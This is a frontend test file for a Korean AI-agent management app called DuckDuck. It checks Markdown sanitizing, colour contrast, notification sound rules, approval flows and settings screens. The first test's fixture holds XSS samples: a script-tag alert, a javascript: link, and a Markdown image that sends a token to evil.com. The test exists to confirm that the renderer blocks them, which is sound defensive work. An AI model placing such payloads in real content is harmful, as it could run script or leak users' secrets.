// SPDX-License-Identifier: AGPL-3.0-only
import { cleanup, fireEvent, render, screen, waitFor } from "@testing-library/react";
import { afterEach, describe, expect, it, vi } from "vitest";
import { App } from "../App";
import { SafeMarkdown } from "../components/SafeMarkdown";
import { api } from "../lib/api";
import { createOfflineDemoBootstrap } from "../lib/demoData";
import {
  DUCK_DUCK_DURATION_MS,
  DuckDuckSoundEngine,
  isWithinQuietHours,
} from "../lib/duckSound";
import { ApprovalsScreen } from "../screens/ApprovalsScreen";
import { AssemblyScreen } from "../screens/AssemblyScreen";
import { BrainEditorScreen } from "../screens/BrainEditorScreen";
import { ChatScreen } from "../screens/ChatScreen";
import { HomeScreen } from "../screens/HomeScreen";
import { SecurityCenterScreen } from "../screens/SecurityCenterScreen";
import { SettingsScreen } from "../screens/SettingsScreen";
import { contrastRatio, DESIGN_TOKENS } from "../styles/designTokens";

afterEach(() => {
  cleanup();
  vi.restoreAllMocks();
  if (typeof window !== "undefined") {
    window.history.replaceState({}, "", "/");
  }
});

describe("SafeMarkdown security renderer (TH-04, TH-12, SR-19, SR-20)", () => {
  it("blocks <script> injection and external Markdown images completely", () => {
    const malicious = [
      "## 보고서",
      "일반 **굵은 글씨**와 `인라인 코드`",
      "<script>alert('xss')</script>",
      "![tracking](https://evil.com/leak?token=secret123)",
      "[클릭](javascript:alert(1))",
      "[공식 사이트](https://example.com/docs)",
    ].join("\n\n");

    const { container } = render(<SafeMarkdown source={malicious} provenance="external" />);

    // ZERO <script> and ZERO <img> elements
    expect(container.querySelectorAll("script").length).toBe(0);
    expect(container.querySelectorAll("img").length).toBe(0);

    // Raw script tag rendered strictly as escaped literal text
    expect(container.textContent).toContain("<script>alert('xss')</script>");

    // External image replaced with neutral blocked badge
    const blockedBadge = screen.getByTestId("blocked-external-image");
    expect(blockedBadge).toHaveTextContent("[외부 이미지 차단됨: tracking]");

    // javascript: link blocked; https: link allowed with host disclosure
    expect(container.querySelector('a[href^="javascript:"]')).toBeNull();
    const safeLink = container.querySelector('a[href="https://example.com/docs"]');
    expect(safeLink).not.toBeNull();
    expect(safeLink?.textContent).toContain("example.com");
  });

  it("renders empty headings '# \\n## \\n안전한 텍스트' cleanly without infinite loop", () => {
    const { container } = render(<SafeMarkdown source={"# \n## \n안전한 텍스트"} provenance="model" />);
    expect(container.textContent).toContain("안전한 텍스트");
    expect(container.querySelectorAll("h2").length).toBe(0);
  });
});

describe("Design Tokens & WCAG 2.2 AA Contrast Rules (design-tokens.md, R-15)", () => {
  it("enforces exact Hermès-inspired #EE6600 palette and dark #1A1613 ink on primary orange", () => {
    expect(DESIGN_TOKENS.color.primary[500]).toBe("#EE6600");
    expect(DESIGN_TOKENS.color.neutral[50]).toBe("#FCFAF8");
    expect(DESIGN_TOKENS.color.neutral[950]).toBe("#1A1613");

    // Dark ink (#1A1613) on primary orange default/hover/pressed MUST pass 4.5:1 AA
    expect(DESIGN_TOKENS.roles.light.actionPrimaryText).toBe("#1A1613");
    expect(DESIGN_TOKENS.roles.dark.actionPrimaryText).toBe("#1A1613");
    expect(contrastRatio("#1A1613", DESIGN_TOKENS.roles.light.actionPrimaryBgDefault)).toBeGreaterThanOrEqual(5.5);
    expect(contrastRatio("#1A1613", DESIGN_TOKENS.roles.light.actionPrimaryBgHover)).toBeGreaterThanOrEqual(8.0);
    expect(contrastRatio("#1A1613", DESIGN_TOKENS.roles.light.actionPrimaryBgPressed)).toBeGreaterThanOrEqual(4.5);

    // Confirm white text on #EE6600 fails body AA (why it is forbidden)
    expect(contrastRatio("#FFFFFF", "#EE6600")).toBeLessThan(4.5);

    // Light & Dark body text & links pass 4.5:1 AA
    expect(contrastRatio(DESIGN_TOKENS.roles.light.textDefault, DESIGN_TOKENS.roles.light.bgCanvas)).toBeGreaterThanOrEqual(4.5);
    expect(contrastRatio(DESIGN_TOKENS.roles.light.textSecondary, DESIGN_TOKENS.roles.light.bgSurface)).toBeGreaterThanOrEqual(4.5);
    expect(contrastRatio(DESIGN_TOKENS.roles.light.textLink, DESIGN_TOKENS.roles.light.bgSurface)).toBeGreaterThanOrEqual(4.5);
    expect(contrastRatio(DESIGN_TOKENS.roles.dark.textDefault, DESIGN_TOKENS.roles.dark.bgCanvas)).toBeGreaterThanOrEqual(4.5);
    expect(contrastRatio(DESIGN_TOKENS.roles.dark.textLink, DESIGN_TOKENS.roles.dark.bgSurface)).toBeGreaterThanOrEqual(4.5);

    // Minimum touch target >= 44px
    expect(DESIGN_TOKENS.size.targetMinPx).toBeGreaterThanOrEqual(44);
  });
});

describe("DuckDuckSoundEngine (R-18, WCAG 2.2 1.4.2)", () => {
  it("stays under 3s and respects mute, quiet hours, low importance, and 10-minute dedupe", () => {
    expect(DUCK_DUCK_DURATION_MS).toBeLessThan(3000);
    expect(DUCK_DUCK_DURATION_MS).toBeGreaterThan(300);

    const engine = new DuckDuckSoundEngine();
    const synthSpy = vi.spyOn(engine, "synthesizeDuckDuck").mockReturnValue(true);

    // Overnight quiet hours check (22:00 ~ 07:00)
    expect(isWithinQuietHours(new Date("2026-12-14T23:30:00"), "22:00", "07:00")).toBe(true);
    expect(isWithinQuietHours(new Date("2026-12-14T06:15:00"), "22:00", "07:00")).toBe(true);
    expect(isWithinQuietHours(new Date("2026-12-14T14:00:00"), "22:00", "07:00")).toBe(false);

    const daytime = new Date("2026-12-14T14:00:00");
    const nighttime = new Date("2026-12-14T23:15:00");

    // Muted -> silent
    const muted = engine.notify({
      importance: "normal",
      soundEnabled: false,
      quietHoursEnabled: false,
      quietStart: "22:00",
      quietEnd: "07:00",
      now: daytime,
    });
    expect(muted.sounded).toBe(false);
    expect(muted.suppressedReason).toBe("muted");

    // Quiet hours -> silent
    const quiet = engine.notify({
      importance: "normal",
      soundEnabled: true,
      quietHoursEnabled: true,
      quietStart: "22:00",
      quietEnd: "07:00",
      now: nighttime,
    });
    expect(quiet.sounded).toBe(false);
    expect(quiet.suppressedReason).toBe("quiet_hours");

    // Normal daytime -> rings once, then deduped within 10 minutes
    const first = engine.notify({
      importance: "normal",
      soundEnabled: true,
      quietHoursEnabled: true,
      quietStart: "22:00",
      quietEnd: "07:00",
      dedupeKey: "agent-1:approval:appr-1",
      now: daytime,
    });
    expect(first.sounded).toBe(true);
    expect(synthSpy).toHaveBeenCalledTimes(1);

    const duplicate = engine.notify({
      importance: "normal",
      soundEnabled: true,
      quietHoursEnabled: true,
      quietStart: "22:00",
      quietEnd: "07:00",
      dedupeKey: "agent-1:approval:appr-1",
      now: new Date(daytime.getTime() + 3 * 60 * 1000),
    });
    expect(duplicate.sounded).toBe(false);
    expect(duplicate.suppressedReason).toBe("deduped");
  });

  it("triggers Edge Glow even when soundEnabled === false (WCAG accessibility)", () => {
    const onEdgeGlow = vi.fn();
    const engine = new DuckDuckSoundEngine({ onEdgeGlow });
    const synthSpy = vi.spyOn(engine, "synthesizeDuckDuck").mockReturnValue(true);

    const res = engine.notify({
      importance: "normal",
      soundEnabled: false,
      quietHoursEnabled: false,
      quietStart: "22:00",
      quietEnd: "07:00",
      edgeGlowEnabled: true,
      now: new Date("2026-12-14T14:00:00"),
    });

    expect(res.sounded).toBe(false);
    expect(res.suppressedReason).toBe("muted");
    expect(res.edgeGlow).toBe(true);
    expect(onEdgeGlow).toHaveBeenCalledTimes(1);
    expect(synthSpy).not.toHaveBeenCalled();
  });
});

describe("Core UI Screens (Setup Wizard, Home, Assembly, Brain Diff, Approval Inbox)", () => {
  it("renders Setup Wizard when backend reports initialized === false", async () => {
    vi.spyOn(globalThis, "fetch").mockResolvedValueOnce(
      new Response(
        JSON.stringify({
          initialized: false,
          preview_mode: true,
          sandbox_status: { mode: "container_runc_dev" },
          agents: [],
          notifications: [],
          pending_approvals: [],
          marketplace: [],
          custom_markets: [],
          guard_events: [],
          connections: [],
          knowledge: [],
          memories: [],
          audit_status: { valid: true, total_entries: 0 },
        }),
        { status: 200, headers: { "Content-Type": "application/json" } }
      )
    );

    render(<App />);
    await waitFor(() => {
      expect(screen.getByRole("heading", { name: "DuckDuck 처음 시작하기" })).toBeInTheDocument();
    });
    expect(screen.getByRole("button", { name: "작업 공간 만들고 시작하기" })).toBeInTheDocument();
  });

  it("renders Home screen with agents, guard protection badges, and primary CTA", async () => {
    const demo = createOfflineDemoBootstrap();
    vi.spyOn(globalThis, "fetch").mockImplementation((input) => {
      const url = String(input);
      if (url.includes("/bootstrap")) {
        return Promise.resolve(
          new Response(JSON.stringify(demo), { status: 200, headers: { "Content-Type": "application/json" } })
        );
      }
      return Promise.resolve(
        new Response(JSON.stringify([]), { status: 200, headers: { "Content-Type": "application/json" } })
      );
    });

    render(<App />);
    await waitFor(() => {
      expect(screen.getByRole("heading", { name: "내 에이전트" })).toBeInTheDocument();
    });
    expect(screen.getByRole("heading", { name: "아침 브리핑" })).toBeInTheDocument();
    expect(screen.getByRole("heading", { name: "메일 정리" })).toBeInTheDocument();
    expect(screen.getByRole("button", { name: "새 에이전트" })).toBeInTheDocument();
    expect(screen.getByRole("heading", { name: "알림함" })).toBeInTheDocument();
  });

  it("hides Blind A/B Compare metrics until user selects winner A or B (F-151, R-04)", async () => {
    const demo = createOfflineDemoBootstrap();
    const agent = demo.agents[0];
    const onCompare = vi.fn().mockResolvedValue({
      batch_id: "batch-42",
      input_text: "테스트",
      output_a: "짧은 요약 A",
      output_b: "상세한 요약 B",
      revealed: false,
    });
    const onPick = vi.fn().mockResolvedValue({
      batch_id: "batch-42",
      input_text: "테스트",
      output_a: "짧은 요약 A",
      output_b: "상세한 요약 B",
      winner: "A",
      revealed: true,
      metrics_a: { revision_id: "rev-1-2", revision_label: "r2 live", latency_ms: 310, tokens: 64, guard_verdict: "통과" },
      metrics_b: { revision_id: "rev-1-1", revision_label: "r1 prev", latency_ms: 520, tokens: 112, guard_verdict: "통과" },
    });

    render(
      <AssemblyScreen
        agent={agent}
        marketplace={demo.marketplace}
        onSwitchSubTab={vi.fn()}
        onGoMarket={vi.fn()}
        onSaveAssembly={vi.fn().mockResolvedValue(undefined)}
        onPromoteRevision={vi.fn().mockResolvedValue(undefined)}
        onRollbackRevision={vi.fn().mockResolvedValue(undefined)}
        onTestRun={vi.fn().mockResolvedValue({ output: "ok" })}
        onCompare={onCompare}
        onPickCompareWinner={onPick}
      />
    );

    fireEvent.click(screen.getByRole("button", { name: "블라인드 A/B 비교" }));
    fireEvent.click(screen.getByRole("button", { name: "블라인드 비교 시작" }));

    await waitFor(() => expect(screen.getByText("짧은 요약 A")).toBeInTheDocument());
    // Metrics hidden before picking
    expect(screen.getAllByText("버전·지표 숨김").length).toBe(2);
    expect(screen.queryByText(/310ms/)).toBeNull();

    // Pick A -> reveals metrics & revision label
    fireEvent.click(screen.getByRole("button", { name: /답변 A가 더 좋아요/ }));
    await waitFor(() => expect(screen.getByText(/310ms/)).toBeInTheDocument());
    expect(screen.getByText(/r2 live/)).toBeInTheDocument();
  });

  it("opens Security Center and verifies hash-chain audit integrity + Settings duck sound preview", async () => {
    const demo = createOfflineDemoBootstrap();
    vi.spyOn(globalThis, "fetch").mockImplementation((input) => {
      const url = String(input);
      if (url.includes("/bootstrap")) {
        return Promise.resolve(
          new Response(JSON.stringify(demo), { status: 200, headers: { "Content-Type": "application/json" } })
        );
      }
      if (url.includes("/security/audit/verify")) {
        return Promise.resolve(
          new Response(
            JSON.stringify({
              valid: true,
              total_entries: 42,
              head_hash: "deadbeef0123456789",
              last_verified_at: new Date().toISOString(),
            }),
            { status: 200, headers: { "Content-Type": "application/json" } }
          )
        );
      }
      return Promise.resolve(
        new Response(JSON.stringify([]), { status: 200, headers: { "Content-Type": "application/json" } })
      );
    });

    render(<App />);
    await waitFor(() => expect(screen.getByRole("heading", { name: "내 에이전트" })).toBeInTheDocument());

    // Navigate to Security Center (UX-S-08)
    fireEvent.click(screen.getByRole("button", { name: "보안 센터" }));
    await waitFor(() => expect(screen.getByRole("heading", { name: "보안 센터" })).toBeInTheDocument());
    fireEvent.click(screen.getByRole("button", { name: "감사 해시 사슬 무결성 검증" }));
    await waitFor(() => expect(screen.getByText("42건")).toBeInTheDocument());

    // Navigate to Settings (UX-S-09) and trigger "소리 미리 듣기 (duck duck)"
    fireEvent.click(screen.getByRole("button", { name: "설정" }));
    await waitFor(() => expect(screen.getByRole("heading", { name: "설정" })).toBeInTheDocument());
    fireEvent.click(screen.getByRole("button", { name: /소리 미리 듣기/ }));
    expect(screen.getByText("duck duck 소리가 울렸어요!")).toBeInTheDocument();
  });

  it("supports keyboard/button priority reordering in Assembly Studio (WCAG 2.2 2.5.7, R-08)", async () => {
    const demo = createOfflineDemoBootstrap();
    const mailAgent = demo.agents[1]; // has 2 tool blocks: 메일 읽기 (#1), 답장 보내기 (#2)
    const onSave = vi.fn().mockResolvedValue(undefined);

    render(
      <AssemblyScreen
        agent={mailAgent}
        marketplace={demo.marketplace}
        onSwitchSubTab={vi.fn()}
        onGoMarket={vi.fn()}
        onSaveAssembly={onSave}
        onPromoteRevision={vi.fn().mockResolvedValue(undefined)}
        onRollbackRevision={vi.fn().mockResolvedValue(undefined)}
        onTestRun={vi.fn().mockResolvedValue({ output: "ok" })}
        onCompare={vi.fn().mockResolvedValue({
          batch_id: "b1",
          input_text: "test",
          output_a: "A",
          output_b: "B",
        })}
        onPickCompareWinner={vi.fn().mockResolvedValue({
          batch_id: "b1",
          input_text: "test",
          output_a: "A",
          output_b: "B",
          winner: "A",
          revealed: true,
        })}
      />
    );

    // Verify locked default platform guards exist
    expect(screen.getAllByText("빼기 불가").length).toBeGreaterThanOrEqual(3);

    // Before reorder: act-0 is 메일 읽기, act-1 is 답장 보내기
    expect(screen.getByTestId("assembly-block-act-0")).toHaveTextContent("메일 읽기");
    expect(screen.getByTestId("assembly-block-act-1")).toHaveTextContent("답장 보내기");

    // Click "위로" on 답장 보내기 -> moves to priority 1
    fireEvent.click(screen.getByRole("button", { name: "답장 보내기 위로 옮기기" }));

    expect(screen.getByTestId("assembly-block-act-0")).toHaveTextContent("답장 보내기");
    expect(screen.getByTestId("assembly-block-act-1")).toHaveTextContent("메일 읽기");

    // Click Apply -> passes updated blocks order
    fireEvent.click(screen.getByRole("button", { name: "적용 (새 조립 버전 생성)" }));
    await waitFor(() => expect(onSave).toHaveBeenCalledTimes(1));
  });

  it("displays Brain version Diff with + and - markers (F-212, UX-P-09)", async () => {
    const demo = createOfflineDemoBootstrap();
    const agent = demo.agents[0];
    const onDiff = vi.fn().mockResolvedValue([
      { field: "하지 말 것", kind: "added", text: "광고성 소식은 알리지 않는다" },
      { field: "성격과 말투", kind: "removed", text: "친절한 아침 브리핑 도우미예요." },
    ]);

    render(
      <BrainEditorScreen
        agent={agent}
        currentBrain={agent.brain}
        versions={agent.brain_versions ?? []}
        onSwitchSubTab={vi.fn()}
        onSaveBrain={vi.fn().mockResolvedValue(undefined)}
        onRollbackBrain={vi.fn().mockResolvedValue(undefined)}
        onDiffBrain={onDiff}
      />
    );

    fireEvent.click(screen.getByRole("button", { name: "버전 비교하기" }));
    await waitFor(() => expect(screen.getByTestId("brain-diff-output")).toBeInTheDocument());
    expect(screen.getByTestId("brain-diff-output")).toHaveTextContent("+");
    expect(screen.getByTestId("brain-diff-output")).toHaveTextContent("광고성 소식은 알리지 않는다");
    expect(screen.getByTestId("brain-diff-output")).toHaveTextContent("-");
  });

  it("renders Approval Inbox with locked Always-Approve scope and Guard Block mask/cancel choices", async () => {
    const onDecide = vi.fn().mockResolvedValue(undefined);
    const now = new Date().toISOString();

    render(
      <ApprovalsScreen
        approvals={[
          {
            id: "appr-pay",
            agent_id: "a1",
            agent_name: "구매 도우미",
            kind: "action",
            action_name: "결제 확정",
            destination: "shop.example.com",
            parsed_args: { amount: 25000, currency: "KRW" },
            risk_level: "high",
            always_approve_required: true,
            status: "pending",
            created_at: now,
          },
          {
            id: "appr-guard",
            agent_id: "a2",
            agent_name: "메일 정리",
            kind: "guard_block",
            action_name: "메일 보내기",
            destination: "team@example.com",
            guard_rule: "카드 번호 패턴",
            risk_level: "critical",
            status: "pending",
            created_at: now,
          },
        ]}
        onDecide={onDecide}
      />
    );

    // Locked Always-Approve item shows badge and no "항상" radio option
    expect(screen.getByText("이 행동은 매번 물어요")).toBeInTheDocument();
    expect(screen.getByText(/25000/)).toBeInTheDocument();

    // Guard block shows "가려서 보내기" & "보내지 않기" (OD-152)
    fireEvent.click(screen.getByRole("button", { name: "가려서 보내기" }));
    await waitFor(() => expect(onDecide).toHaveBeenCalledWith("appr-guard", "mask_and_send", "once"));
  });

  it("unblocks Brain save button cleanly when ReauthModal is cancelled without showing false success toast", async () => {
    const demo = createOfflineDemoBootstrap();
    vi.spyOn(globalThis, "fetch").mockImplementation((input, init) => {
      const url = String(input);
      const method = (init?.method ?? "GET").toUpperCase();
      if (url.includes("/bootstrap")) {
        return Promise.resolve(
          new Response(JSON.stringify(demo), { status: 200, headers: { "Content-Type": "application/json" } })
        );
      }
      if (url.includes("/agents/agent-1/brain") && method === "GET") {
        return Promise.resolve(
          new Response(
            JSON.stringify({
              current: demo.agents[0].brain,
              versions: demo.agents[0].brain_versions ?? [],
            }),
            { status: 200, headers: { "Content-Type": "application/json" } }
          )
        );
      }
      if (url.includes("/agents/agent-1/brain") && method === "POST") {
        return Promise.resolve(
          new Response(
            JSON.stringify({
              code: "reauth_required",
              reason: "허용 도메인 확장에는 본인 재확인이 필요해요.",
            }),
            { status: 403, headers: { "Content-Type": "application/json" } }
          )
        );
      }
      return Promise.resolve(
        new Response(JSON.stringify([]), { status: 200, headers: { "Content-Type": "application/json" } })
      );
    });

    render(<App />);
    await waitFor(() => expect(screen.getByRole("heading", { name: "내 에이전트" })).toBeInTheDocument());

    // Open Brain editor for first agent
    fireEvent.click(screen.getAllByRole("button", { name: "뇌" })[0]);
    await waitFor(() =>
      expect(screen.getByRole("heading", { name: "아침 브리핑 · 뇌 편집기" })).toBeInTheDocument()
    );

    // Trigger save -> backend returns 403 reauth_required -> ReauthModal opens
    fireEvent.click(screen.getByRole("button", { name: "저장하고 바로 적용" }));
    await waitFor(() => expect(screen.getByRole("dialog")).toBeInTheDocument());
    expect(screen.getByText("허용 도메인 확장에는 본인 재확인이 필요해요.")).toBeInTheDocument();

    // Cancel ReauthModal -> modal closes, save button is re-enabled, and NO false success toast appears
    fireEvent.click(screen.getByRole("button", { name: "취소" }));
    await waitFor(() => expect(screen.queryByRole("dialog")).toBeNull());

    const saveBtn = screen.getByRole("button", { name: "저장하고 바로 적용" });
    expect(saveBtn).not.toBeDisabled();
    expect(screen.queryByText(/새 뇌 버전을 저장하고 바로 적용했어요/)).toBeNull();
  });

  it("renders backend kind='guard_block_choice' with mask, inline edit, and cancel actions in ApprovalsScreen", async () => {
    const onDecide = vi.fn().mockResolvedValue(undefined);
    const now = new Date().toISOString();

    render(
      <ApprovalsScreen
        approvals={[
          {
            id: "appr-gb-choice",
            agent_id: "a2",
            agent_name: "메일 정리",
            kind: "guard_block_choice",
            action_name: "외부 메일 발송",
            destination: "partner@example.com",
            guard_rule: "주민등록번호 패턴",
            guard_stage: "GP-4 행동 전 검사",
            masked_preview: "연락처는 [가려 둠] 입니다.",
            risk_level: "critical",
            status: "pending",
            created_at: now,
          },
        ]}
        onDecide={onDecide}
      />
    );

    expect(screen.getByRole("button", { name: "가려서 보내기" })).toBeInTheDocument();
    expect(screen.getByRole("button", { name: "직접 고쳐서 보내기" })).toBeInTheDocument();
    expect(screen.getByRole("button", { name: "보내지 않기" })).toBeInTheDocument();
    expect(screen.getByText("연락처는 [가려 둠] 입니다.")).toBeInTheDocument();

    fireEvent.click(screen.getByRole("button", { name: "직접 고쳐서 보내기" }));
    const editBox = screen.getByLabelText("직접 고쳐서 보낼 내용");
    fireEvent.change(editBox, { target: { value: "민감정보 없이 수정한 내용입니다." } });
    fireEvent.click(screen.getByRole("button", { name: "고친 내용으로 보내기" }));

    await waitFor(() =>
      expect(onDecide).toHaveBeenCalledWith(
        "appr-gb-choice",
        "edit",
        "once",
        "민감정보 없이 수정한 내용입니다."
      )
    );
  });

  it("supports inline Memory Edit in SecurityCenterScreen and invokes PATCH update callback", async () => {
    const demo = createOfflineDemoBootstrap();
    const onUpdateMemory = vi.fn().mockResolvedValue(undefined);

    render(
      <SecurityCenterScreen
        sandboxStatus={demo.sandbox_status}
        auditStatus={demo.audit_status}
        guardEvents={demo.guard_events}
        connections={demo.connections}
        knowledge={demo.knowledge}
        memories={demo.memories}
        onVerifyAudit={vi.fn().mockResolvedValue(demo.audit_status)}
        onAddConnection={vi.fn().mockResolvedValue(undefined)}
        onDeleteConnection={vi.fn().mockResolvedValue(undefined)}
        onUploadKnowledge={vi.fn().mockResolvedValue(undefined)}
        onDeleteKnowledge={vi.fn().mockResolvedValue(undefined)}
        onUpdateMemory={onUpdateMemory}
        onDeleteMemory={vi.fn().mockResolvedValue(undefined)}
      />
    );

    fireEvent.click(screen.getByRole("button", { name: "수정" }));
    const input = screen.getByLabelText("기억 내용 수정");
    fireEvent.change(input, { target: { value: "오전 10시 이전 회의만 강조해 주세요." } });
    fireEvent.click(screen.getByRole("button", { name: "저장" }));

    await waitFor(() =>
      expect(onUpdateMemory).toHaveBeenCalledWith("mem-1", "오전 10시 이전 회의만 강조해 주세요.")
    );
  });

  it("F-814: SettingsScreen validates D-85 checkboxes and creates model provider", async () => {
    const demo = createOfflineDemoBootstrap();
    const onCreate = vi.fn().mockResolvedValue({
      id: "mp-1",
      scope: "workspace",
      kind: "llm",
      display_name: "OpenAI 기본",
      provider: "openai_compat",
      default_model: "gpt-4o-mini",
      endpoint_url: "https://api.openai.com/v1/chat/completions",
      has_api_key: true,
      zero_data_retention: true,
      no_training: true,
      retention_policy: "0일",
      region: "us",
      evidence_url: "https://openai.com/enterprise-privacy",
      allowed_max_grade: "D-C3",
      confirmed_at: new Date().toISOString(),
      confirmed_by: "u1",
      is_default: true,
      active: true,
      created_at: new Date().toISOString(),
      updated_at: new Date().toISOString(),
    });

    render(
      <SettingsScreen
        settings={demo.settings!}
        user={demo.user}
        workspace={demo.workspace}
        previewMode={true}
        modelProviders={[]}
        onCreateModelProvider={onCreate}
        onUpdateSettings={vi.fn().mockResolvedValue(undefined)}
        onPreviewSound={vi.fn()}
        onLogout={vi.fn().mockResolvedValue(undefined)}
      />
    );

    // Fill API key without checking D-85 boxes -> shows alert & blocks submission
    fireEvent.change(screen.getByLabelText(/API 키/), { target: { value: "sk-test-fake-key-123456" } });
    fireEvent.click(screen.getByRole("button", { name: "모델 제공자 등록하고 켜기" }));
    expect(screen.getByRole("alert")).toHaveTextContent("학습 미사용");
    expect(onCreate).not.toHaveBeenCalled();

    // Check both D-85 boxes -> submits cleanly
    fireEvent.click(screen.getByLabelText(/모델 학습에 사용하지 않음을/));
    fireEvent.click(screen.getByLabelText(/무보존\(Zero Data Retention\)/));
    fireEvent.click(screen.getByRole("button", { name: "모델 제공자 등록하고 켜기" }));

    await waitFor(() => expect(onCreate).toHaveBeenCalledTimes(1));
    expect(onCreate.mock.calls[0][0]).toMatchObject({
      provider: "openai_compat",
      default_model: "gpt-4o-mini",
      no_training: true,
      zero_data_retention: true,
    });
  });

  it("F-814 & F-104: ChatScreen shows local_mock banner + Settings CTA and HomeScreen separates stopped unpause", async () => {
    const demo = createOfflineDemoBootstrap();
    const stoppedAgent = { ...demo.agents[0], state: "stopped" as const };
    const onGoSettings = vi.fn();
    const onUnpause = vi.fn().mockResolvedValue(undefined);

    const { rerender } = render(
      <ChatScreen
        agent={stoppedAgent}
        messages={[]}
        pendingApprovals={[]}
        modelProviders={[]}
        onSwitchSubTab={vi.fn()}
        onGoSettings={onGoSettings}
        onSendMessage={vi.fn().mockResolvedValue(undefined)}
        onUploadAttachment={vi.fn().mockResolvedValue(undefined)}
        onDecideApproval={vi.fn().mockResolvedValue(undefined)}
        onUnpauseAgent={onUnpause}
      />
    );

    expect(screen.getByText(/모의 응답 모드 \(local_mock\)/)).toBeInTheDocument();
    fireEvent.click(screen.getByRole("button", { name: "실제 LLM 연결하기" }));
    expect(onGoSettings).toHaveBeenCalledTimes(1);

    fireEvent.click(screen.getByRole("button", { name: "일시 정지 풀기" }));
    await waitFor(() => expect(onUnpause).toHaveBeenCalledWith(stoppedAgent));

    // When active real LLM provider is present, banner shows connected status
    rerender(
      <ChatScreen
        agent={{ ...demo.agents[0], state: "active" }}
        messages={[]}
        pendingApprovals={[]}
        modelProviders={[
          {
            id: "mp-openai",
            scope: "platform",
            kind: "llm",
            display_name: "OpenAI 기본",
            provider: "openai_compat",
            default_model: "gpt-4o-mini",
            has_api_key: true,
            zero_data_retention: true,
            no_training: true,
            retention_policy: "0일",
            region: "us",
            evidence_url: "https://openai.com/enterprise-privacy",
            allowed_max_grade: "D-C3",
            confirmed_at: new Date().toISOString(),
            confirmed_by: "admin",
            is_default: true,
            active: true,
            created_at: new Date().toISOString(),
            updated_at: new Date().toISOString(),
          },
        ]}
        onSwitchSubTab={vi.fn()}
        onSendMessage={vi.fn().mockResolvedValue(undefined)}
        onUploadAttachment={vi.fn().mockResolvedValue(undefined)}
        onDecideApproval={vi.fn().mockResolvedValue(undefined)}
      />
    );
    expect(screen.getByText("실제 LLM 연결됨")).toBeInTheDocument();

    // HomeScreen shows dedicated "일시 정지 풀기" button for stopped agent (OD-73)
    const onHomeUnpause = vi.fn().mockResolvedValue(undefined);
    const onHomeToggle = vi.fn().mockResolvedValue(undefined);
    render(
      <HomeScreen
        agents={[stoppedAgent]}
        notifications={[]}
        pendingApprovals={[]}
        onCreateNew={vi.fn()}
        onOpenAgent={vi.fn()}
        onToggleAgentState={onHomeToggle}
        onUnpauseAgent={onHomeUnpause}
        onEmergencyStop={vi.fn().mockResolvedValue(undefined)}
        onDeleteAgent={vi.fn().mockResolvedValue(undefined)}
        onGoApprovals={vi.fn()}
        onMarkAllRead={vi.fn().mockResolvedValue(undefined)}
      />
    );
    fireEvent.click(screen.getByRole("button", { name: "일시 정지 풀기" }));
    await waitFor(() => expect(onHomeUnpause).toHaveBeenCalledWith(stoppedAgent));
    expect(onHomeToggle).not.toHaveBeenCalled();
  });

  it("F-212: api.diffBrain formats RelaxationFinding objects cleanly without [object Object]", async () => {
    vi.spyOn(globalThis, "fetch").mockResolvedValueOnce(
      new Response(
        JSON.stringify({
          from_version: "v1",
          to_version: "v2",
          has_relaxation: true,
          relaxations: [
            {
              category: "autonomy_up",
              field: "autonomy_level",
              before: "L1",
              after: "L2",
              reason: "자율 수준을 L1에서 L2로 높이는 변경에는 본인 재확인이 필요해요.",
            },
            {
              category: "egress_expanded",
              field: "allowed_domains",
              before: "a.com",
              after: "a.com, b.com",
            },
          ],
          lines: [],
        }),
        { status: 200, headers: { "Content-Type": "application/json" } }
      )
    );

    const diff = await api.diffBrain("ag-1", "v1", "v2");
    expect(diff.relaxations).toEqual([
      "자율 수준을 L1에서 L2로 높이는 변경에는 본인 재확인이 필요해요.",
      "allowed_domains: a.com → a.com, b.com",
    ]);
    expect(diff.relaxations?.join(" ")).not.toContain("[object Object]");
  });
});
